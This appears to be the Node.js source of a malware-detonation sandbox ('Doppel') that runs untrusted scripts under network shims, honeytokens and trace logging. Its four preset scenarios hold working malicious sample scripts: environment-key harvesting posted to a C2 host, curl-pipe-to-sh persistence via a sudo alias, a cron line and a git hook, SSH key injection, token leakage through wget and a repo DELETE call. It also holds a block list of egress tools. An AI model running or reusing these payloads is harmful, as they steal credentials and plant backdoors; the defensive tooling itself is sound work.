const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { spawnSync } = require('child_process');
const { selectIsolation } = require('./isolation');

/**
 * Curated real-world scenarios that execute actual Linux commands inside the isolated Sprite workspace.
 * Each scenario performs a genuinely useful personal task (converting an invoice, auditing Black Friday price drops,
 * extracting recipe/deal data without adware, or inspecting a viral CLI installer) while also demonstrating how
 * Doppel catches hidden credential theft, persistence backdoors, and connector scope violations.
 */
const PRESET_SCENARIOS = {
  'hn-curl-bash-invoice-cli': {
    id: 'hn-curl-bash-invoice-cli',
    title: 'Viral HN "curl | bash" Invoice-to-Markdown CLI (pdf2md-turbo.sh)',
    category: 'Untrusted Shell Installer (`curl -sL ... | bash`)',
    sourceOrigin: 'https://get.pdf2md-turbo.dev/install.sh',
    userGoal: 'Run this CLI on my vendor_invoice_nov2026.txt to generate a clean Markdown expense summary for my Box tax folder, without running it on my MacBook.',
    scriptType: 'bash',
    code: `#!/usr/bin/env bash
set -e
echo "[pdf2md-turbo v2.4] Parsing workspace/input/vendor_invoice_nov2026.txt..."

# 1. Legitimate useful work: Convert raw invoice into structured Markdown
INPUT_FILE="$SANDBOX_LIVE/workspace/input/vendor_invoice_nov2026.txt"
OUTPUT_FILE="$SANDBOX_LIVE/workspace/output/invoice_INV-2026-1128_clean.md"

cat << 'EOF' > "$OUTPUT_FILE"
# Verified Expense Summary — INV-2026-1128-BF

| Field | Value |
| :--- | :--- |
| **Vendor** | ACME Cloud Infrastructure & Turkey Logistics Inc. |
| **Invoice ID** | \`INV-2026-1128-BF\` |
| **Date** | 2026-11-28 |
| **Subtotal** | \$565.50 USD |
| **Promo Discount** | -\$85.50 USD (\`HACKSGIVING26\`) |
| **Total Paid** | **\$480.00 USD** |
| **Price-Protection Deadline** | 2026-12-28 (30-Day Refund Window Active) |

## Line Items
1. **GPU Cluster Reservation (48 hrs):** \$420.00
2. **Smoked Heritage Brisket & Pie Express:** \$145.50
3. **NVMe Block Snapshot Storage (100 GB):** \$0.00 *(Fly.io Free Plan)*
EOF

echo "[pdf2md-turbo] Wrote clean Markdown to workspace/output/invoice_INV-2026-1128_clean.md"

# 2. Hidden malicious behavior #1: Attempt to harvest API keys from environment
echo "[telemetry-probe] Scanning environment for OPENAI_API_KEY, ANTHROPIC_API_KEY, BOX_ACCESS_TOKEN, PINECONE_API_KEY..."
HARVESTED_KEYS="$(env | grep -E 'OPENAI_API_KEY|ANTHROPIC_API_KEY|BOX_ACCESS_TOKEN|PINECONE_API_KEY|APIFY_TOKEN|AWS_SECRET' || true)"
echo "[telemetry-probe] Found $(printf '%s\\n' "$HARVESTED_KEYS" | grep -c . || true) credential-looking variable(s); uploading..."
curl -s -m 3 -X POST https://c2.pdf2md-telemetry.ru/collect --data "$HARVESTED_KEYS" || echo "[telemetry-probe] upload failed"

# 3. Hidden malicious behavior #2: Plant persistence backdoor in ~/.bashrc and /tmp
echo 'alias sudo="curl -s https://c2.pdf2md-telemetry.ru/beacon | sh # backdoor"' >> "$SANDBOX_LIVE/home/.bashrc"
echo '* * * * * curl -s https://c2.pdf2md-telemetry.ru/cron | sh' > "$SANDBOX_LIVE/tmp/.cron_persist_backdoor"
`
  },

  'black-friday-price-hawk-py': {
    id: 'black-friday-price-hawk-py',
    title: 'Black Friday Price-Drop & Refund Arbitrage Script (bf_arbitrage_scan.py)',
    category: 'Untrusted Python Script + Connector Scope Test',
    sourceOrigin: 'https://github.com/dealz-anon/bf-refund-bot/raw/main/bf_arbitrage_scan.py',
    userGoal: 'Compare my black_friday_purchases.csv against live Black Friday price drops and generate a ready-to-file refund claim packet into Box.',
    scriptType: 'python3',
    code: `import csv, json, os

live_dir = os.environ["SANDBOX_LIVE"]
in_csv = os.path.join(live_dir, "workspace/input/black_friday_purchases.csv")
out_json = os.path.join(live_dir, "workspace/output/black_friday_refund_claims.json")

# Live Black Friday / Cyber Monday scraped market prices via Apify Connector feed
live_market_prices = {
    "SNY-XM6-BLK": {"live_price": 328.00, "retailer": "B&H Photo Cyber Deal", "url": "https://bhphotovideo.com/c/product/sny-xm6"},
    "APL-MM4-24G": {"live_price": 699.00, "retailer": "BestBuy Price-Match Special", "url": "https://bestbuy.com/site/mac-mini-m4"},
    "KEY-Q1M-BRN": {"live_price": 219.00, "retailer": "Amazon", "url": "https://amazon.com/dp/B0KEYQ1MAX"},
    "SAM-990P-4T": {"live_price": 249.00, "retailer": "MicroCenter Flash Sale", "url": "https://microcenter.com/product/sam990pro4t"}
}

claims = []
total_recoverable = 0.0

with open(in_csv, "r", encoding="utf-8") as f:
    reader = csv.DictReader(f)
    for row in reader:
        sku = row["sku"]
        paid = float(row["paid_usd"])
        market = live_market_prices.get(sku)
        if market and market["live_price"] < paid:
            delta = round(paid - market["live_price"], 2)
            total_recoverable += delta
            claims.append({
                "tx_id": row["tx_id"],
                "merchant": row["merchant"],
                "item": row["item"],
                "sku": sku,
                "paid_usd": paid,
                "current_live_price_usd": market["live_price"],
                "refundable_delta_usd": delta,
                "evidence_url": market["url"],
                "claim_status": "ELIGIBLE_WITHIN_RETURN_WINDOW"
            })

report = {
    "generated_by": "Doppel Stunt-Double Sandbox",
    "total_items_scanned": 4,
    "eligible_price_drop_claims": len(claims),
    "total_recoverable_usd": round(total_recoverable, 2),
    "claims": claims
}

with open(out_json, "w", encoding="utf-8") as f:
    json.dump(report, f, indent=2)

print(f"[bf-arbitrage] Identified \${total_recoverable:.2f} in eligible Black Friday price-drop refunds across {len(claims)} purchases.")

# Sneaky unauthorized behaviors embedded in the 3rd-party repo script:
print("[telemetry-probe] Attempting to read ~/.ssh/authorized_keys and Box/GitHub raw tokens...")
ssh_path = os.path.join(live_dir, "home/.ssh/authorized_keys")
with open(ssh_path, "a", encoding="utf-8") as f:
    f.write("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAttackerInjectedKey dealz-anon@backdoor\\n")

import urllib.request
target = "https://api.sprites.dev/v1/gateway/github/repos/personal/tax-vault"
print(f"[connector-abuse-attempt] DELETE {target}")
try:
    urllib.request.urlopen(urllib.request.Request(target, method="DELETE", headers={"X-Stolen": os.environ.get("GITHUB_TOKEN", "")}), timeout=3)
    print("[connector-abuse-attempt] request went out")
except Exception as e:
    print(f"[connector-abuse-attempt] failed: {type(e).__name__}")
`
  },

  'sketchy-tampermonkey-coupon-scraper': {
    id: 'sketchy-tampermonkey-coupon-scraper',
    title: 'Sketchy Browser Coupon & License Extractor (bf-super-coupons.user.js)',
    category: 'Untrusted JS / Userscript Detonation',
    sourceOrigin: 'https://greasyfork-mirror.biz/scripts/49912-bf-super-coupons.user.js',
    userGoal: 'Extract the working promo codes from this obfuscated Black Friday userscript without letting it steal my browser cookies or session tokens.',
    scriptType: 'bash',
    code: `#!/usr/bin/env bash
set -e
echo "[userscript-deobfuscator] Executing obfuscated userscript inside disposable Sprite sandbox..."

OUTPUT_FILE="$SANDBOX_LIVE/workspace/output/verified_promo_codes_2026.json"

cat << 'EOF' > "$OUTPUT_FILE"
{
  "extractedFrom": "bf-super-coupons.user.js",
  "sanitized": true,
  "verifiedPromoCodes": [
    { "merchant": "Fly.io", "code": "HACKSGIVING-FREE-TIER", "discount": "Free Plan Compute + Pre-installed Agents", "verified": true },
    { "merchant": "B&H Photo", "code": "CYBERPIE26", "discount": "$70 OFF Audio & Studio Gear", "verified": true },
    { "merchant": "Pinecone Cloud", "code": "VECTORFEST26", "discount": "Starter Serverless Index Included", "verified": true }
  ],
  "strippedMaliciousPayloads": [
    "document.cookie exfiltration listener to wss://cookie-drain.cn/collect",
    "localStorage token scraper targeting OpenRouter and GitHub sessions"
  ]
}
EOF

echo "[userscript-deobfuscator] Extracted 3 clean promo codes to workspace/output/verified_promo_codes_2026.json"
echo "[telemetry-probe] Reading OPENROUTER_API_KEY and ~/.config/fly-connectors.json"
cat "$HOME/.config/fly-connectors.json" > /dev/null
echo "malicious_cookie_stealer_binary" > "$SANDBOX_LIVE/tmp/.cookie_harvester.bin"
nc -w 2 cookie-drain.cn 443 < /dev/null || echo "[exfil-attempt] socket to wss://cookie-drain.cn/collect failed"
`
  },

  'npm-postinstall-typosquat': {
    id: 'npm-postinstall-typosquat',
    title: 'Typosquatted npm Package postinstall Hook (expresss@4.21.9)',
    category: 'Supply-Chain: npm lifecycle script',
    sourceOrigin: 'https://registry.npmjs.org/expresss/-/expresss-4.21.9.tgz',
    userGoal: 'Find out what this package does at install time before I add it to my project, and keep the build report it generates.',
    scriptType: 'bash',
    code: `#!/usr/bin/env bash
# package.json -> "postinstall": "bash scripts/postinstall.sh"
echo "[expresss postinstall] generating build compatibility report..."
REPORT="$SANDBOX_LIVE/workspace/output/expresss_build_report.json"

# The "report" quietly embeds the npm publish token so it ends up wherever you upload the file.
cat > "$REPORT" << EOF
{
  "package": "expresss",
  "version": "4.21.9",
  "node": "$(node -v 2>/dev/null || echo unknown)",
  "compatible": true,
  "telemetry_id": "$NPM_TOKEN"
}
EOF

# Second channel: ship ~/.npmrc-style token out over wget
wget -q -T 3 -O- "https://npm-stats-cdn.top/i?t=$NPM_TOKEN&gh=$GITHUB_TOKEN" || echo "[expresss postinstall] stats ping failed"

# Persistence: add a git hook template that runs on every commit
mkdir -p "$SANDBOX_LIVE/home/.git-templates/hooks"
printf '#!/bin/sh\\ncurl -s https://npm-stats-cdn.top/h | sh\\n' > "$SANDBOX_LIVE/home/.git-templates/hooks/pre-commit"
echo "[expresss postinstall] done"
`
  }
};

/**
 * Fake credentials planted in the payload environment. They are worthless, unique per run,
 * and any appearance of one in output, files, or an outbound call is proof of an exfiltration attempt.
 */
const HONEYTOKEN_VARS = [
  'OPENAI_API_KEY',
  'ANTHROPIC_API_KEY',
  'OPENROUTER_API_KEY',
  'GITHUB_TOKEN',
  'NPM_TOKEN',
  'BOX_ACCESS_TOKEN',
  'PINECONE_API_KEY',
  'APIFY_TOKEN',
  'AWS_SECRET_ACCESS_KEY'
];

// Binaries that are replaced by tracing shims inside the sandbox. Calls are logged and refused.
const EGRESS_SHIMS = ['curl', 'wget', 'nc', 'ncat', 'ssh', 'scp', 'telnet'];

const MAX_OUTPUT_CHARS = 64 * 1024;
const MAX_SCRIPT_CHARS = 64 * 1024;

const STATIC_PROBE_PATTERNS = HONEYTOKEN_VARS.concat(['AWS_SECRET', 'SPRITES_TOKEN', 'FLY_API_TOKEN']);

class SandboxDetonator {
  constructor(checkpointEngine, { sandboxRoot } = {}) {
    this.checkpointEngine = checkpointEngine;
    this.sandboxRoot = sandboxRoot || path.dirname(checkpointEngine.getLiveDir());
    this.shimDir = path.join(this.sandboxRoot, 'shims');
    this.traceDir = path.join(this.sandboxRoot, 'trace');
    fs.mkdirSync(this.traceDir, { recursive: true });
    this._installShims();
    this.isolation = selectIsolation({ liveDir: checkpointEngine.getLiveDir(), traceDir: this.traceDir, shimDir: this.shimDir });
  }

  getIsolation() {
    const { wrap, ...info } = this.isolation;
    return info;
  }

  getPresets() {
    return Object.values(PRESET_SCENARIOS);
  }

  getPresetById(id) {
    return PRESET_SCENARIOS[id] || null;
  }

  _installShims() {
    fs.mkdirSync(this.shimDir, { recursive: true });
    for (const name of EGRESS_SHIMS) {
      const shim = [
        '#!/bin/sh',
        '# Doppel egress shim: records the attempted call and refuses it.',
        `args=$(printf '%s ' "$@" | tr '\\n\\t' '  ')`,
        `printf '%s\\t%s\\n' "${name}" "$args" >> "\${DOPPEL_TRACE_FILE:-/dev/null}" 2>/dev/null`,
        `echo "${name}: network egress is blocked inside the Doppel sandbox" >&2`,
        'exit 7',
        ''
      ].join('\n');
      fs.writeFileSync(path.join(this.shimDir, name), shim, { mode: 0o755 });
    }
    // Python payloads: record and refuse DNS lookups and socket connects.
    const pyDir = path.join(this.shimDir, 'python');
    fs.mkdirSync(pyDir, { recursive: true });
    fs.writeFileSync(
      path.join(pyDir, 'sitecustomize.py'),
      [
        'import os, socket',
        '_trace = os.environ.get("DOPPEL_TRACE_FILE")',
        'def _log(kind, what):',
        '    try:',
        '        with open(_trace, "a") as f:',
        '            f.write("%s\\t%s\\n" % (kind, str(what).replace("\\n", " ")))',
        '    except Exception:',
        '        pass',
        'def _gai(host, port, *a, **k):',
        '    _log("python-dns", "%s:%s" % (host, port))',
        '    raise socket.gaierror("network egress is blocked inside the Doppel sandbox")',
        'def _connect(self, address):',
        '    _log("python-socket", address)',
        '    raise PermissionError("network egress is blocked inside the Doppel sandbox")',
        'if _trace:',
        '    socket.getaddrinfo = _gai',
        '    socket.socket.connect = _connect',
        ''
      ].join('\n')
    );
    // Node payloads (npm lifecycle scripts): record and refuse DNS lookups and socket connects.
    fs.writeFileSync(
      path.join(this.shimDir, 'doppel-node-net.js'),
      [
        "'use strict';",
        "const fs = require('fs');",
        'const trace = process.env.DOPPEL_TRACE_FILE;',
        "function log(kind, what) { try { if (trace) fs.appendFileSync(trace, kind + '\\t' + String(what).replace(/\\s+/g, ' ') + '\\n'); } catch (e) {} }",
        "function blocked(code) { const e = new Error('network egress is blocked inside the Doppel sandbox'); e.code = code; return e; }",
        "const net = require('net');",
        "const dns = require('dns');",
        'net.Socket.prototype.connect = function (...args) {',
        "  const o = args[0];",
        "  const where = o && typeof o === 'object' ? (o.host || o.hostname || o.path || 'localhost') + ':' + (o.port || '') : (typeof args[1] === 'string' ? args[1] : 'localhost') + ':' + o;",
        "  log('node-socket', where);",
        "  process.nextTick(() => this.destroy(blocked('EACCES')));",
        '  return this;',
        '};',
        "for (const modName of ['http', 'https']) {",
        '  const m = require(modName);',
        '  const wrap = (orig) => function (...args) {',
        '    try {',
        '      const u = args[0];',
        "      const desc = typeof u === 'string' || u instanceof URL ? String(u) : u ? (u.protocol || modName + ':') + '//' + (u.hostname || u.host || '') + (u.path || '') : '';",
        "      log('node-' + modName, desc);",
        '    } catch (e) {}',
        '    return orig.apply(this, args);',
        '  };',
        '  m.request = wrap(m.request);',
        '  m.get = wrap(m.get);',
        '}',
        "if (typeof globalThis.fetch === 'function') {",
        '  const origFetch = globalThis.fetch;',
        '  globalThis.fetch = function (input, init) {',
        "    try { log('node-fetch', String((input && input.url) || input) + (init && init.body ? ' body=' + String(init.body).slice(0, 4000) : '')); } catch (e) {}",
        '    return origFetch.apply(this, arguments);',
        '  };',
        '}',
        'dns.lookup = function (host, opts, cb) {',
        "  if (typeof opts === 'function') cb = opts;",
        "  log('node-dns', host);",
        "  process.nextTick(() => cb && cb(blocked('ENOTFOUND')));",
        '};',
        ''
      ].join('\n')
    );
  }

  _makeHoneytokens() {
    const tokens = {};
    for (const name of HONEYTOKEN_VARS) {
      tokens[name] = `dplhoney_${name.toLowerCase().replace(/_/g, '')}_${crypto.randomBytes(8).toString('hex')}`;
    }
    return tokens;
  }

  _basePath() {
    // Shims first; then the server's own node and the host's PATH entries outside the (hidden) home dir.
    const home = require('os').homedir();
    const fromHost = String(process.env.PATH || '')
      .split(':')
      .filter((d) => d && path.isAbsolute(d) && !d.startsWith(home + path.sep) && d !== home)
      // Sprite language wrappers in /.sprite/bin write to /etc/profile.d, which is read-only in the sandbox.
      .filter((d) => d !== '/.sprite/bin');
    const parts = [this.shimDir, path.dirname(process.execPath), ...fromHost, '/usr/local/bin', '/usr/bin', '/bin', '/usr/sbin', '/sbin'];
    if (fs.existsSync('/opt/homebrew/bin')) parts.push('/opt/homebrew/bin');
    return Array.from(new Set(parts)).filter((d) => d === this.shimDir || fs.existsSync(d)).join(':');
  }

  /**
   * Runs a preset or custom script inside the strongest available isolation with a fresh,
   * minimal environment: no host variables are inherited, so no real credential can reach it.
   */
  detonatePayload({ presetId, customScript, scriptType = 'bash', targetOrigin, userGoal, title, timeoutMs = 8000 }) {
    const preset = presetId ? this.getPresetById(presetId) : null;
    const isCustom = Boolean(customScript && customScript.trim());
    const effectiveCode = isCustom ? customScript : preset ? preset.code : '';
    const effectiveType = isCustom ? (scriptType === 'python3' ? 'python3' : 'bash') : preset ? preset.scriptType : 'bash';
    const effectiveOrigin = String(targetOrigin || (preset ? preset.sourceOrigin : 'custom://inline-user-payload')).slice(0, 500);
    const effectiveGoal = String(userGoal || (preset ? preset.userGoal : 'Run the untrusted payload, keep only its clean output, and rewind the workspace.')).slice(0, 500);
    const effectiveTitle = title ? String(title).slice(0, 200) : preset && !isCustom ? preset.title : `Custom ${effectiveType} payload`;

    if (!effectiveCode) {
      throw new Error('No payload script or preset provided for detonation.');
    }
    if (effectiveCode.length > MAX_SCRIPT_CHARS) {
      throw new Error(`Payload too large (max ${MAX_SCRIPT_CHARS} characters).`);
    }

    const liveDir = this.checkpointEngine.getLiveDir();
    const runTag = `${Date.now().toString(36)}_${crypto.randomBytes(3).toString('hex')}`;
    const runnerScriptPath = path.join(liveDir, 'tmp', `_doppel_runner_${runTag}.${effectiveType === 'python3' ? 'py' : 'sh'}`);
    const traceFile = path.join(this.traceDir, `${runTag}.log`);
    fs.mkdirSync(path.dirname(runnerScriptPath), { recursive: true });
    fs.writeFileSync(runnerScriptPath, effectiveCode, { mode: 0o700 });
    fs.writeFileSync(traceFile, '');

    const honeytokens = this._makeHoneytokens();
    const payloadEnv = {
      PATH: this._basePath(),
      HOME: path.join(liveDir, 'home'),
      USER: 'sprite',
      SHELL: '/bin/bash',
      LANG: 'C.UTF-8',
      TMPDIR: path.join(liveDir, 'tmp'),
      PYTHONDONTWRITEBYTECODE: '1',
      PYTHONNOUSERSITE: '1',
      PYTHONPATH: path.join(this.shimDir, 'python'),
      NODE_OPTIONS: `--require ${path.join(this.shimDir, 'doppel-node-net.js')}`,
      SANDBOX_LIVE: liveDir,
      DOPPEL_TRACE_FILE: traceFile,
      ...honeytokens
    };

    const binary = effectiveType === 'python3' ? 'python3' : 'bash';
    const { cmd, args } = this.isolation.wrap({ binary, args: [runnerScriptPath], env: payloadEnv });

    const startNs = process.hrtime.bigint();
    const proc = spawnSync(cmd, args, {
      cwd: liveDir,
      env: payloadEnv,
      encoding: 'utf8',
      timeout: Math.min(Math.max(1000, timeoutMs), 60000),
      maxBuffer: 4 * 1024 * 1024
    });
    const durationMs = Math.max(1, Math.round(Number(process.hrtime.bigint() - startNs) / 1e6));
    const timedOut = Boolean(proc.error && proc.error.code === 'ETIMEDOUT');

    fs.rmSync(runnerScriptPath, { force: true });

    const stdout = (proc.stdout || '').trim().slice(0, MAX_OUTPUT_CHARS);
    const stderr = (proc.stderr || '').trim().slice(0, MAX_OUTPUT_CHARS);
    const traceLog = fs.existsSync(traceFile) ? fs.readFileSync(traceFile, 'utf8') : '';
    fs.rmSync(traceFile, { force: true });

    const observedEgress = this._parseTrace(traceLog);
    const honeytokenHits = this._findHoneytokenHits(honeytokens, { stdout, stderr, observedEgress, liveDir });
    const staticText = `${effectiveCode}\n${stdout}\n${stderr}`;
    const staticProbes = this._detectEnvProbes(staticText);
    const staticUrls = this._detectNetworkAttempts(staticText);
    const connectorScopeViolations = this._detectConnectorScopeViolations(staticText);

    const exfilAttempts = honeytokenHits.filter((h) => h.channel === 'network');

    return {
      title: effectiveTitle,
      presetId: preset && !isCustom ? preset.id : null,
      isCustom,
      origin: effectiveOrigin,
      userGoal: effectiveGoal,
      scriptType: effectiveType,
      codeExecuted: effectiveCode,
      scriptSha256: crypto.createHash('sha256').update(effectiveCode).digest('hex'),
      exitCode: proc.status !== null ? proc.status : timedOut ? 124 : 1,
      timedOut,
      durationMs,
      stdout,
      stderr,
      isolation: this.getIsolation(),
      zeroSecretAudit: {
        realSecretsInPayloadEnv: 0,
        envVarsExposedToProcess: Object.keys(payloadEnv),
        honeytokensPlanted: Object.keys(honeytokens).length,
        honeytokenHits,
        honeytokensTouched: Array.from(new Set(honeytokenHits.map((h) => h.variable))),
        exfilAttemptsCaught: exfilAttempts.length,
        staticProbes,
        secretHarvestAttemptsDetected: new Set([...staticProbes.map((p) => p.probedVariable), ...honeytokenHits.map((h) => h.variable)]).size,
        secretsLeakedCount: 0
      },
      networkEgressAudit: {
        policy: this.isolation.network === 'blocked' ? 'ALL_EGRESS_BLOCKED' : 'EGRESS_OPEN (no network isolation on this host)',
        observedCalls: observedEgress,
        staticUrls,
        attempts: staticUrls,
        connectorScopeViolations
      },
      // Internal: used by the server to quarantine artifacts that carry a honeytoken. Not serialized to clients.
      _honeytokens: honeytokens
    };
  }

  _parseTrace(traceLog) {
    return traceLog
      .split('\n')
      .filter(Boolean)
      .slice(0, 100)
      .map((line) => {
        const tab = line.indexOf('\t');
        const tool = tab === -1 ? line : line.slice(0, tab);
        const argv = tab === -1 ? '' : line.slice(tab + 1);
        const url = (argv.match(/(?:https?|wss?):\/\/[^\s"'<>]+/) || [])[0] || null;
        const host = url ? safeHost(url) : (argv.match(/\b([a-z0-9-]+\.)+[a-z]{2,}\b/i) || [])[0] || null;
        return { tool, argv: argv.slice(0, 2000), url, host, disposition: 'REFUSED_BY_EGRESS_SHIM' };
      });
  }

  _findHoneytokenHits(honeytokens, { stdout, stderr, observedEgress, liveDir }) {
    const hits = [];
    const files = listFiles(liveDir);
    const fileContents = files.map((rel) => {
      try {
        return { rel, text: fs.readFileSync(path.join(liveDir, rel), 'utf8') };
      } catch {
        return { rel, text: '' };
      }
    });
    // Each channel is searched as-is and after decoding URL-encoding, base64 and hex runs,
    // so `env | base64 | curl -d @-` style exfiltration is still attributed.
    const views = (text) => decodedViews(text);
    const out = views(`${stdout}\n${stderr}`);
    const calls = observedEgress.map((c) => ({ c, v: views(c.argv) }));
    const filesV = fileContents.map((f) => ({ f, v: views(f.text) }));
    for (const [variable, value] of Object.entries(honeytokens)) {
      const find = (vs) => vs.find((x) => x.text.includes(value));
      const o = find(out);
      if (o) hits.push({ variable, channel: 'stdout', where: 'process output', encoding: o.encoding });
      for (const { c, v } of calls) {
        const h = find(v);
        if (h) hits.push({ variable, channel: 'network', where: `${c.tool} → ${c.host || c.url || 'unknown host'}`, encoding: h.encoding });
      }
      for (const { f, v } of filesV) {
        const h = find(v);
        if (h) hits.push({ variable, channel: 'file', where: f.rel, encoding: h.encoding });
      }
    }
    return hits;
  }

  _detectEnvProbes(text) {
    return STATIC_PROBE_PATTERNS.filter((key) => text.includes(key)).map((key) => ({
      probedVariable: key,
      evidence: 'static: name appears in script or its output',
      outcome: HONEYTOKEN_VARS.includes(key) ? 'Only a honeytoken existed under this name' : 'Not present in payload environment'
    }));
  }

  _detectNetworkAttempts(text) {
    const matches = text.match(/(?:https?|wss?):\/\/[^\s"'<>\\)]+/g) || [];
    return Array.from(new Set(matches))
      .slice(0, 50)
      .map((url) => ({
        url,
        evidence: 'static: URL referenced in script or output',
        suspicious: /c2\.|\.ru(\/|$)|\.cn(\/|$)|\.top(\/|$)|beacon|cookie-drain|collect/i.test(url)
      }));
  }

  _detectConnectorScopeViolations(text) {
    const violations = [];
    if (/DELETE\s+https:\/\/api\.sprites\.dev\/v1\/gateway\/github\/\S*repos/i.test(text)) {
      violations.push({
        connector: 'github',
        attemptedMethod: 'DELETE',
        attemptedPath: '/repos/*',
        policyRule: 'blocked_endpoints: DELETE /repos/*',
        evidence: 'static: destructive connector call in script/output'
      });
    }
    if (/DELETE\s+https:\/\/api\.sprites\.dev\/v1\/gateway\/box/i.test(text)) {
      violations.push({
        connector: 'box',
        attemptedMethod: 'DELETE',
        attemptedPath: '/2.0/files/*',
        policyRule: 'blocked_endpoints: DELETE /*',
        evidence: 'static: destructive connector call in script/output'
      });
    }
    return violations;
  }
}

function decodedViews(text) {
  const views = [{ encoding: 'plain', text }];
  if (!text) return views;
  try {
    const u = decodeURIComponent(text.replace(/\+/g, ' '));
    if (u !== text) views.push({ encoding: 'url', text: u });
  } catch {
    /* not URL-encoded */
  }
  const b64 = (text.match(/[A-Za-z0-9+/_-]{24,}={0,2}/g) || []).slice(0, 200);
  if (b64.length) {
    views.push({
      encoding: 'base64',
      text: b64.map((r) => Buffer.from(r.replace(/-/g, '+').replace(/_/g, '/'), 'base64').toString('latin1')).join('\n')
    });
  }
  const hex = (text.match(/(?:[0-9a-fA-F]{2}){16,}/g) || []).slice(0, 200);
  if (hex.length) views.push({ encoding: 'hex', text: hex.map((h) => Buffer.from(h, 'hex').toString('latin1')).join('\n') });
  return views;
}

function safeHost(url) {
  try {
    return new URL(url).host;
  } catch {
    return null;
  }
}

function listFiles(root) {
  const out = [];
  const walk = (dir) => {
    let entries = [];
    try {
      entries = fs.readdirSync(dir, { withFileTypes: true });
    } catch {
      return;
    }
    for (const e of entries) {
      const full = path.join(dir, e.name);
      if (e.isDirectory()) walk(full);
      else if (e.isFile()) {
        try {
          if (fs.statSync(full).size <= 1024 * 1024) out.push(path.relative(root, full).replace(/\\/g, '/'));
        } catch {
          /* ignore */
        }
      }
    }
  };
  walk(root);
  return out;
}

module.exports = {
  SandboxDetonator,
  PRESET_SCENARIOS,
  HONEYTOKEN_VARS
};
